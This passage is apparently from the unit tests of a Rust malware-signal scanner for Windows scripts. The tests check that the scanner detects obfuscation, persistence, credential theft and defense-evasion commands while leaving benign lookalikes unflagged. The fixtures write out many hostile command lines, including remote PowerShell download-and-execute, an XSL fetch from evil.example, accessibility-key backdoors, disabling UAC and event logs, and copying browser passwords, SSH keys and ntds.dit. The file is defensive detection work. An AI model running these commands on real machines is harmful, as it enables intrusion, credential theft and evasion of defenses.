        assert!(ids("<html><script>eval(atob(\"YWxlcnQoMSk=\"));</script></html>", "hta")
            .contains(&"obf_eval_decode".to_string()));
        assert!(!ids("<html><script>var x = atob(\"aGVsbG8=\");</script></html>", "hta")
            .contains(&"obf_eval_decode".to_string()));
    }

    #[test]
    fn resolves_base64_and_encoded_command_variables_and_colon_switch() {
        let payload = "IEX (New-Object Net.WebClient).DownloadString('http://x.invalid/a')";
        let mut bytes = Vec::new();
        for unit in payload.encode_utf16() {
            bytes.extend_from_slice(&unit.to_le_bytes());
        }
        let b64 = B64.encode(bytes);
        let from_b64 = format!("$B64Data = '{b64}'\n[Convert]::FromBase64String($B64Data)\n");
        let found = ids(&from_b64, "ps1");
        assert!(found.contains(&"ps_frombase64".to_string()));
        assert!(found.contains(&"ps_iex".to_string()));
        assert!(found.contains(&"ps_download".to_string()));
        let encoded = format!("$EncCmd = '{b64}'\npowershell.exe -NoProfile -enc $EncCmd\n");
        let found = ids(&encoded, "ps1");
        assert!(found.contains(&"ps_encoded_command".to_string()));
        assert!(found.contains(&"ps_iex".to_string()));
        assert!(found.contains(&"ps_download".to_string()));
        let colon = format!("powershell.exe -NoProfile -EncodedCommand:{b64}\n");
        let found = ids(&colon, "ps1");
        assert!(found.contains(&"ps_encoded_command".to_string()));
        assert!(found.contains(&"ps_iex".to_string()));
    }

    #[test]
    fn detects_char_cast_build_and_ignores_trivial_chars() {
        let codes = [
            73, 69, 88, 40, 78, 101, 119, 45, 79, 98, 106, 101, 99, 116, 41, 46, 68, 111, 119,
            110, 108, 111, 97, 100,
        ];
        let expr: Vec<String> = codes.iter().map(|code| format!("[char]{code}")).collect();
        let script = format!("IEX ({})\n", expr.join(" + "));
        let found = ids(&script, "ps1");
        assert!(found.contains(&"obf_chr_build".to_string()));
        assert!(found.contains(&"obf_dynamic_exec".to_string()));
        let benign = "[char]10 + [char]13 + [char]32 + [char]34; ".repeat(10);
        assert!(!ids(&benign, "ps1").contains(&"obf_chr_build".to_string()));
    }

    #[test]
    fn wmi_persistence_requires_creation_and_ps_shell_aliases_are_scoped() {
        let pos = "Set b = GetObject(\"winmgmts:root\\\\subscription:__FilterToConsumerBinding\").SpawnInstance_\nb.Put_\n";
        assert!(ids(pos, "vbs").contains(&"persist_wmi_event".to_string()));
        let neg = "Set c = GetObject(\"winmgmts:\").Get(\"ActiveScriptEventConsumer\")\n";
        assert!(!ids(neg, "vbs").contains(&"persist_wmi_event".to_string()));
        assert!(ids("curl https://x.invalid/a.ps1 -OutFile a.ps1\n", "ps1")
            .contains(&"ps_download".to_string()));
        assert!(!ids("curl http://x.invalid/a -o a.bin\n", "bat")
            .contains(&"ps_download".to_string()));
        assert!(ids("Stop-Process -Name lsass -Force\n", "ps1")
            .contains(&"defense_process_kill_critical".to_string()));
        assert!(ids("esentutl.exe /y C:\\Windows\\NTDS\\ntds.dit /d C:\\temp\\ntds.dit\n", "bat")
            .contains(&"credential_dump".to_string()));
    }

    #[test]
    fn registry_hijack_rundll32_and_startup_set_content_are_detected() {
        let winlogon = "reg add \"HKLM\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Winlogon\" /v Shell /t REG_SZ /d \"cmd.exe\" /f\r\n";
        assert!(ids(winlogon, "bat").contains(&"persist_registry_hijack".to_string()));
        let appinit = "reg add \"HKLM\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Windows\" /v AppInit_DLLs /t REG_SZ /d \"C:\\temp\\evil.dll\" /f\r\n";
        assert!(ids(appinit, "bat").contains(&"persist_registry_hijack".to_string()));
        let ifeo = "reg add \"HKLM\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Image File Execution Options\\notepad.exe\" /v Debugger /t REG_SZ /d \"cmd.exe\" /f\r\n";
        assert!(ids(ifeo, "bat").contains(&"persist_registry_hijack".to_string()));
        let query = "reg query \"HKLM\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Winlogon\" /v Shell\r\n";
        assert!(!ids(query, "bat").contains(&"persist_registry_hijack".to_string()));
        assert!(ids("rundll32.exe javascript:\"\\..\\mshtml,RunHTMLApplication \";alert(1)\r\n", "bat")
            .contains(&"rundll32_script_host".to_string()));
        assert!(!ids("rundll32.exe user32.dll,LockWorkStation\r\n", "bat")
            .contains(&"rundll32_script_host".to_string()));
        let startup = "Set-Content -Path \"$env:APPDATA\\Microsoft\\Windows\\Start Menu\\Programs\\Startup\\upd.ps1\" -Value 'Write-Host x'\n";
        assert!(ids(startup, "ps1").contains(&"persist_startup_copy".to_string()));
    }

    #[test]
    fn language_mode_accessibility_and_uac_rules_require_strong_evidence() {
        let lm = "$ExecutionContext.SessionState.LanguageMode = \"FullLanguage\"\n";
        assert!(ids(lm, "ps1").contains(&"ps_language_mode_bypass".to_string()));
        let lm_type = "[System.Management.Automation.LanguageMode]::FullLanguage\n";
        assert!(ids(lm_type, "ps1").contains(&"ps_language_mode_bypass".to_string()));
        assert!(!ids("Write-Host $ExecutionContext.SessionState.LanguageMode\n", "ps1")
            .contains(&"ps_language_mode_bypass".to_string()));

        let acc = "copy /y C:\\Windows\\System32\\cmd.exe C:\\Windows\\System32\\sethc.exe\r\n";
        assert!(ids(acc, "bat").contains(&"persist_accessibility_backdoor".to_string()));
        let acc_ps = "Copy-Item $env:WINDIR\\System32\\cmd.exe $env:WINDIR\\System32\\utilman.exe -Force\n";
        assert!(ids(acc_ps, "ps1").contains(&"persist_accessibility_backdoor".to_string()));
        let backup = "copy C:\\Windows\\System32\\sethc.exe C:\\backup\\sethc.exe.bak\r\n";
        assert!(!ids(backup, "bat").contains(&"persist_accessibility_backdoor".to_string()));

        let uac = "reg add \"HKLM\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Policies\\System\" /v EnableLUA /t REG_DWORD /d 0 /f\r\n";
        assert!(ids(uac, "bat").contains(&"defense_uac_registry_disable".to_string()));
        let uac_ps = "Set-ItemProperty -Path 'HKLM:\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Policies\\System' -Name ConsentPromptBehaviorAdmin -Value 0\n";
        assert!(ids(uac_ps, "ps1").contains(&"defense_uac_registry_disable".to_string()));
        let query = "reg query \"HKLM\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Policies\\System\" /v EnableLUA\r\n";
        assert!(!ids(query, "bat").contains(&"defense_uac_registry_disable".to_string()));
        let enable = "reg add \"HKLM\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Policies\\System\" /v EnableLUA /t REG_DWORD /d 1 /f\r\n";
        assert!(!ids(enable, "bat").contains(&"defense_uac_registry_disable".to_string()));
    }

    #[test]
    fn browser_credentials_explorer_run_and_eventlog_rules_require_context() {
        let copy_cred = "copy \"%LOCALAPPDATA%\\Google\\Chrome\\User Data\\Default\\Login Data\" \"%TEMP%\\ld.dat\"\r\n";
        assert!(ids(copy_cred, "bat").contains(&"credential_browser_steal".to_string()));
        let zip_cred = "Compress-Archive -Path \"$env:APPDATA\\Mozilla\\Firefox\\Profiles\\x\\logins.json\" -DestinationPath \"$env:TEMP\\f.zip\"\n";
        assert!(ids(zip_cred, "ps1").contains(&"credential_browser_steal".to_string()));
        let benign_cred = "copy \"C:\\Users\\a\\Documents\\login data notes.txt\" \"D:\\backup\\\"\r\n";
        assert!(!ids(benign_cred, "bat").contains(&"credential_browser_steal".to_string()));

        let explorer_run = "reg add \"HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Policies\\Explorer\\Run\" /v Updater /t REG_SZ /d \"C:\\Users\\Public\\u.exe\" /f\r\n";
        assert!(ids(explorer_run, "bat").contains(&"persist_explorer_run".to_string()));
        let explorer_query = "reg query \"HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Policies\\Explorer\\Run\" /v Updater\r\n";
        assert!(!ids(explorer_query, "bat").contains(&"persist_explorer_run".to_string()));
        let explorer_net = "$k = [Microsoft.Win32.Registry]::CurrentUser.CreateSubKey(\"Software\\Microsoft\\Windows\\CurrentVersion\\Policies\\Explorer\\Run\"); $k.SetValue(\"Updater\", \"C:\\Temp\\u.exe\")\n";
        assert!(ids(explorer_net, "ps1").contains(&"persist_explorer_run".to_string()));

        let evt_sc = "sc config eventlog start= disabled\r\n";
        assert!(ids(evt_sc, "bat").contains(&"defense_eventlog_disable".to_string()));
        let evt_sl = "wevtutil sl Security /e:false\r\n";
        assert!(ids(evt_sl, "bat").contains(&"defense_eventlog_disable".to_string()));
        let evt_query = "sc query eventlog\r\n";
        assert!(!ids(evt_query, "bat").contains(&"defense_eventlog_disable".to_string()));
        let evt_enable = "wevtutil sl Application /e:true\r\n";
        assert!(!ids(evt_enable, "bat").contains(&"defense_eventlog_disable".to_string()));
    }

    #[test]
    fn screensaver_rdp_and_wifi_rules_require_combined_evidence() {
        let scr = "reg add \"HKCU\\Control Panel\\Desktop\" /v SCRNSAVE.EXE /t REG_SZ /d \"C:\\tmp\\x.scr\" /f\r\n";
        assert!(ids(scr, "bat").contains(&"persist_screensaver".to_string()));
        let scr_ps = "Set-ItemProperty -Path 'HKCU:\\Control Panel\\Desktop' -Name 'SCRNSAVE.EXE' -Value 'C:\\tmp\\x.scr'\n";
        assert!(ids(scr_ps, "ps1").contains(&"persist_screensaver".to_string()));
        let scr_query = "reg query \"HKCU\\Control Panel\\Desktop\" /v SCRNSAVE.EXE\r\n";
        assert!(!ids(scr_query, "bat").contains(&"persist_screensaver".to_string()));

        let rdp = "reg add \"HKLM\\SYSTEM\\CurrentControlSet\\Control\\Terminal Server\" /v fDenyTSConnections /t REG_DWORD /d 0 /f\r\nnetsh advfirewall firewall add rule name=\"RDP\" dir=in protocol=tcp localport=3389 action=allow\r\n";
        assert!(ids(rdp, "bat").contains(&"defense_rdp_enable".to_string()));
        let rdp_reg_only = "reg add \"HKLM\\SYSTEM\\CurrentControlSet\\Control\\Terminal Server\" /v fDenyTSConnections /t REG_DWORD /d 0 /f\r\n";
        assert!(!ids(rdp_reg_only, "bat").contains(&"defense_rdp_enable".to_string()));
        let rdp_blocked = "reg add \"HKLM\\SYSTEM\\CurrentControlSet\\Control\\Terminal Server\" /v fDenyTSConnections /t REG_DWORD /d 1 /f\r\nnetsh advfirewall firewall add rule name=\"RDP\" dir=in protocol=tcp localport=3389 action=allow\r\n";
        assert!(!ids(rdp_blocked, "bat").contains(&"defense_rdp_enable".to_string()));

        let wifi = "netsh wlan show profile name=Home key=clear\r\n";
        assert!(ids(wifi, "bat").contains(&"credential_wifi_dump".to_string()));
        let wifi_plain = "netsh wlan show profile name=Home\r\n";
        assert!(!ids(wifi_plain, "bat").contains(&"credential_wifi_dump".to_string()));
    }

    #[test]
    fn injection_lsa_ppl_and_powershell_logging_rules_require_combined_evidence() {
        let inject = "Add-Type @\"\n[DllImport(\"kernel32\")] static extern IntPtr OpenProcess(int a, bool b, int c);\n[DllImport(\"kernel32\")] static extern IntPtr VirtualAllocEx(IntPtr h, IntPtr p, uint s, uint t, uint pr);\n[DllImport(\"kernel32\")] static extern bool WriteProcessMemory(IntPtr h, IntPtr p, byte[] b, uint s, out IntPtr w);\n\"@\n";
        assert!(ids(inject, "ps1").contains(&"ps_process_injection".to_string()));
        let two_primitives = "Add-Type @\"\n[DllImport(\"kernel32\")] static extern IntPtr OpenProcess(int a, bool b, int c);\n[DllImport(\"kernel32\")] static extern IntPtr VirtualAllocEx(IntPtr h, IntPtr p, uint s, uint t, uint pr);\n\"@\n";
        assert!(!ids(two_primitives, "ps1").contains(&"ps_process_injection".to_string()));

        let lsa = "reg add \"HKLM\\SYSTEM\\CurrentControlSet\\Control\\Lsa\" /v RunAsPPL /t REG_DWORD /d 0 /f\r\n";
        assert!(ids(lsa, "bat").contains(&"defense_lsa_ppl_disable".to_string()));
        let lsa_ps = "Set-ItemProperty -Path 'HKLM:\\SYSTEM\\CurrentControlSet\\Control\\Lsa' -Name RunAsPPLBoot -Value 0\n";
        assert!(ids(lsa_ps, "ps1").contains(&"defense_lsa_ppl_disable".to_string()));
        let lsa_query = "reg query \"HKLM\\SYSTEM\\CurrentControlSet\\Control\\Lsa\" /v RunAsPPL\r\n";
        assert!(!ids(lsa_query, "bat").contains(&"defense_lsa_ppl_disable".to_string()));
        let lsa_on = "reg add \"HKLM\\SYSTEM\\CurrentControlSet\\Control\\Lsa\" /v RunAsPPL /t REG_DWORD /d 1 /f\r\n";
        assert!(!ids(lsa_on, "bat").contains(&"defense_lsa_ppl_disable".to_string()));

        let ps_log = "reg add \"HKLM\\SOFTWARE\\Policies\\Microsoft\\Windows\\PowerShell\\ScriptBlockLogging\" /v EnableScriptBlockLogging /t REG_DWORD /d 0 /f\r\n";
        assert!(ids(ps_log, "bat").contains(&"defense_powershell_logging_disable".to_string()));
        let ps_log_ps = "Set-ItemProperty -Path 'HKLM:\\SOFTWARE\\Policies\\Microsoft\\Windows\\PowerShell\\ModuleLogging' -Name EnableModuleLogging -Value 0\n";
        assert!(ids(ps_log_ps, "ps1").contains(&"defense_powershell_logging_disable".to_string()));
        let ps_log_query = "reg query \"HKLM\\SOFTWARE\\Policies\\Microsoft\\Windows\\PowerShell\\ScriptBlockLogging\" /v EnableScriptBlockLogging\r\n";
        assert!(!ids(ps_log_query, "bat").contains(&"defense_powershell_logging_disable".to_string()));
        let ps_log_on = "reg add \"HKLM\\SOFTWARE\\Policies\\Microsoft\\Windows\\PowerShell\\ScriptBlockLogging\" /v EnableScriptBlockLogging /t REG_DWORD /d 1 /f\r\n";
        assert!(!ids(ps_log_on, "bat").contains(&"defense_powershell_logging_disable".to_string()));
    }

    #[test]
    fn com_hijack_bits_notify_ssh_key_and_lsass_api_rules() {
        let com = "reg add \"HKCU\\Software\\Classes\\CLSID\\{11111111-2222-3333-4444-555555555555}\\InprocServer32\" /ve /d \"C:\\Users\\Public\\evil.dll\" /t REG_SZ /f\r\n";
        assert!(ids(com, "bat").contains(&"persist_com_hijack".to_string()));
        let com_ps = "$k = [Microsoft.Win32.Registry]::CurrentUser.CreateSubKey('Software\\Classes\\CLSID\\{11111111-2222-3333-4444-555555555555}\\InprocServer32'); $k.SetValue('', 'C:\\Temp\\evil.dll')\n";
        assert!(ids(com_ps, "ps1").contains(&"persist_com_hijack".to_string()));
        let com_query = "reg query \"HKCU\\Software\\Classes\\CLSID\\{11111111-2222-3333-4444-555555555555}\\InprocServer32\" /ve\r\n";
        assert!(!ids(com_query, "bat").contains(&"persist_com_hijack".to_string()));
        let com_legit = "reg add \"HKCU\\Software\\Classes\\CLSID\\{11111111-2222-3333-4444-555555555555}\\InprocServer32\" /ve /d \"C:\\Program Files\\Vendor\\app.dll\" /t REG_SZ /f\r\n";
        assert!(!ids(com_legit, "bat").contains(&"persist_com_hijack".to_string()));

        let bits = "bitsadmin /create job /addfile job http://x/a.exe C:\\temp\\a.exe /SetNotifyCmdLine job powershell.exe -enc AAA /resume job\r\n";
        assert!(ids(bits, "bat").contains(&"bitsadmin_notify_exec".to_string()));
        let bits_plain = "bitsadmin /transfer job http://x/a.exe C:\\temp\\a.exe\r\n";
        assert!(!ids(bits_plain, "bat").contains(&"bitsadmin_notify_exec".to_string()));

        let ssh = "copy \"%USERPROFILE%\\.ssh\\id_rsa\" \"%TEMP%\\k.dat\"\r\n";
        assert!(ids(ssh, "bat").contains(&"credential_ssh_key_steal".to_string()));
        let ssh_zip = "Compress-Archive -Path \"$env:USERPROFILE\\.ssh\\id_ed25519\" -DestinationPath \"$env:TEMP\\k.zip\"\n";
        assert!(ids(ssh_zip, "ps1").contains(&"credential_ssh_key_steal".to_string()));
        let ssh_pub = "copy \"%USERPROFILE%\\.ssh\\id_rsa.pub\" \"%TEMP%\\k.pub\"\r\n";
        assert!(!ids(ssh_pub, "bat").contains(&"credential_ssh_key_steal".to_string()));
        let ssh_gen = "ssh-keygen -t ed25519 -f \"$env:USERPROFILE\\.ssh\\id_ed25519\"\n";
        assert!(!ids(ssh_gen, "ps1").contains(&"credential_ssh_key_steal".to_string()));

        let dump = "MiniDumpWriteDump(h, pid, f, 0, 0, 0, 0); // target lsass.exe\n";
        assert!(ids(dump, "ps1").contains(&"credential_dump".to_string()));
        let dump_other = "MiniDumpWriteDump(h, pid, f, 0, 0, 0, 0); // target notepad.exe\n";
        assert!(!ids(dump_other, "ps1").contains(&"credential_dump".to_string()));
    }

    #[test]
    fn wmic_xsl_gpp_cpassword_and_defender_definitions_rules() {
        let wmic_remote = "wmic process get brief /format:\"http://evil.example/x.xsl\"\r\n";
        assert!(ids(wmic_remote, "bat").contains(&"lolbin_wmic_xsl".to_string()));
        let wmic_local = "wmic process get brief /format:\"C:\\temp\\x.xsl\"\r\n";
        assert!(ids(wmic_local, "bat").contains(&"lolbin_wmic_xsl".to_string()));
        let wmic_csv = "wmic process get brief /format:csv\r\n";
        assert!(!ids(wmic_csv, "bat").contains(&"lolbin_wmic_xsl".to_string()));

        let gpp = "type \"\\\\dc\\SYSVOL\\corp\\Policies\\{G}\\Groups.xml\" | findstr cpassword\r\n";
        assert!(ids(gpp, "bat").contains(&"credential_gpp_cpassword".to_string()));
        let gpp_plain = "findstr cpassword C:\\notes.txt\r\n";
        assert!(!ids(gpp_plain, "bat").contains(&"credential_gpp_cpassword".to_string()));

        let mpcmd = "C:\\ProgramData\\Microsoft\\Windows Defender\\Platform\\MpCmdRun.exe -RemoveDefinitions -All\r\n";
        assert!(ids(mpcmd, "bat").contains(&"defense_defender_definitions_remove".to_string()));
        let mpcmd_update = "MpCmdRun.exe -SignatureUpdate\r\n";
        assert!(!ids(mpcmd_update, "bat").contains(&"defense_defender_definitions_remove".to_string()));
    }

    #[test]
    fn installutil_uac_and_office_startup_rules() {
        let uac = "C:\\Windows\\Microsoft.NET\\Framework64\\v4.0.30319\\InstallUtil.exe /logfile= /LogToConsole=false /U C:\\temp\\bypass.exe\r\n";
        assert!(ids(uac, "bat").contains(&"uac_bypass_installutil".to_string()));
        let uac_normal = "C:\\Windows\\Microsoft.NET\\Framework64\\v4.0.30319\\InstallUtil.exe /U C:\\Program Files\\App\\uninstall.exe\r\n";
        assert!(!ids(uac_normal, "bat").contains(&"uac_bypass_installutil".to_string()));
        let uac_no_u = "InstallUtil.exe /LogToConsole=false C:\\temp\\a.exe\r\n";
        assert!(!ids(uac_no_u, "bat").contains(&"uac_bypass_installutil".to_string()));

        let word = "Copy-Item .\\evil.docm \"$env:APPDATA\\Microsoft\\Word\\STARTUP\\evil.docm\"\n";
        assert!(ids(word, "ps1").contains(&"persist_office_startup".to_string()));
        let excel = "Invoke-WebRequest -Uri http://x/a.xlam -OutFile \"$env:APPDATA\\Microsoft\\Excel\\XLSTART\\a.xlam\"\n";
        assert!(ids(excel, "ps1").contains(&"persist_office_startup".to_string()));
        let outlook = "Copy-Item .\\VbaProject.otm \"$env:APPDATA\\Microsoft\\Outlook\\VbaProject.otm\"\n";
        assert!(ids(outlook, "ps1").contains(&"persist_office_startup".to_string()));
        let read_only = "Get-ChildItem \"$env:APPDATA\\Microsoft\\Excel\\XLSTART\"\n";
        assert!(!ids(read_only, "ps1").contains(&"persist_office_startup".to_string()));
        let remove = "Remove-Item \"$env:APPDATA\\Microsoft\\Word\\STARTUP\\old.dotm\"\n";
        assert!(!ids(remove, "ps1").contains(&"persist_office_startup".to_string()));
        let normal_copy = "Copy-Item C:\\docs\\a.docx C:\\backup\\\n";
        assert!(!ids(normal_copy, "ps1").contains(&"persist_office_startup".to_string()));
    }

    #[test]
    fn shared_str_borrows_clean_lowercase_and_keeps_scan_semantics() {
        assert!(matches!(lowercase_shared("echo hello"), SharedStr::Borrowed(_)));
        assert!(matches!(lowercase_shared("Echo Hello"), SharedStr::Shared(_)));
        assert_eq!(lowercase_owned_arc("AbC".to_string()).as_ref(), "abc");
        let lower = "copy c:\\windows\\system32\\cmd.exe c:\\windows\\system32\\sethc.exe\r\n";
        let upper = "COPY C:\\Windows\\System32\\cmd.exe C:\\Windows\\System32\\sethc.exe\r\n";
        assert_eq!(ids(lower, "bat"), ids(upper, "bat"));
        assert!(ids(lower, "bat").contains(&"persist_accessibility_backdoor".to_string()));
    }

    #[test]
    fn analyze_bytes_handles_encodings_gates_and_fallback() {
        let ps = b"powershell.exe -NoProfile -EncodedCommand SQBFAFgA";
        let out = analyze_bytes(ps, ".ps1").unwrap();
        assert_eq!(out["handled"], true);
        assert_eq!(out["applicable"], true);
        assert_eq!(out["kind"], "ps1");
        assert_eq!(out["encoding"], "utf-8");
        assert_eq!(out["truncated"], false);
        assert!(out["signals"].as_array().unwrap().iter().any(|s| s["id"] == "ps_hidden"));

        let mut utf16le = b"\xff\xfe".to_vec();
        utf16le.extend_from_slice(&"Write-Host ok\r\n".encode_utf16().flat_map(u16::to_le_bytes).collect::<Vec<u8>>());
        let out = analyze_bytes(&utf16le, ".ps1").unwrap();
        assert_eq!(out["applicable"], true);
        assert_eq!(out["encoding"], "utf-16-le");

        let mut utf16le_nobom = "powershell -enc SQBFAFgA\r\n".encode_utf16().flat_map(u16::to_le_bytes).collect::<Vec<u8>>();
        utf16le_nobom.truncate(utf16le_nobom.len()); // keep even length
        let out = analyze_bytes(&utf16le_nobom, ".ps1").unwrap();
        assert_eq!(out["applicable"], true);
        assert_eq!(out["encoding"], "utf-16-le");

        let pe = {
            let mut buf = vec![0u8; 0x80];
            buf[..2].copy_from_slice(b"MZ");
            buf[0x3C..0x40].copy_from_slice(&0x40u32.to_le_bytes());
            buf[0x40..0x44].copy_from_slice(b"PE\0\0");
            buf
        };
        let out = analyze_bytes(&pe, ".ps1").unwrap();
        assert_eq!(out["handled"], true);
        assert_eq!(out["applicable"], false);
        assert_eq!(out["kind"], "pe");

        let out = analyze_bytes(b"PK\x03\x04stub", ".ps1").unwrap();
        assert_eq!(out["applicable"], false);
        assert_eq!(out["kind"], "zip");

        let out = analyze_bytes(b"print('hello')\n", ".py").unwrap();
        assert_eq!(out["applicable"], false);
        assert_eq!(out["kind"], "other");

        let markup = b"@media x { font-family: a; border-radius: 1; background-color: b; }\n".repeat(4);
        let out = analyze_bytes(&markup, ".js").unwrap();
        assert_eq!(out["applicable"], false);
        assert_eq!(out["kind"], "markup");

        let gbk = b"\xb2\xe2\xca\xd4\xbd\xc5\xb1\xbe";
        let out = analyze_bytes(gbk, ".bat").unwrap();
        assert_eq!(out["handled"], false);
    }

    #[test]
    fn function_decode_and_scriptblock_obfuscation_are_detected() {
        assert!(ids("<html><script>Function(atob(\"YWxlcnQoMSk=\"))();</script></html>", "hta")
            .contains(&"obf_eval_decode".to_string()));
        assert!(!ids("<html><script>Function(\"return 1\")();</script></html>", "hta")
            .contains(&"obf_eval_decode".to_string()));
        let codes = [
            73, 69, 88, 40, 78, 101, 119, 45, 79, 98, 106, 101, 99, 116, 41, 46, 68, 111, 119,
            110, 108, 111, 97, 100,
        ];
        let expr: Vec<String> = codes.iter().map(|code| format!("[char]{code}")).collect();
        let script = format!("[ScriptBlock]::Create({})\n", expr.join(" + "));
        let found = ids(&script, "ps1");
        assert!(found.contains(&"obf_chr_build".to_string()));
        assert!(found.contains(&"obf_dynamic_exec".to_string()));
    }
}
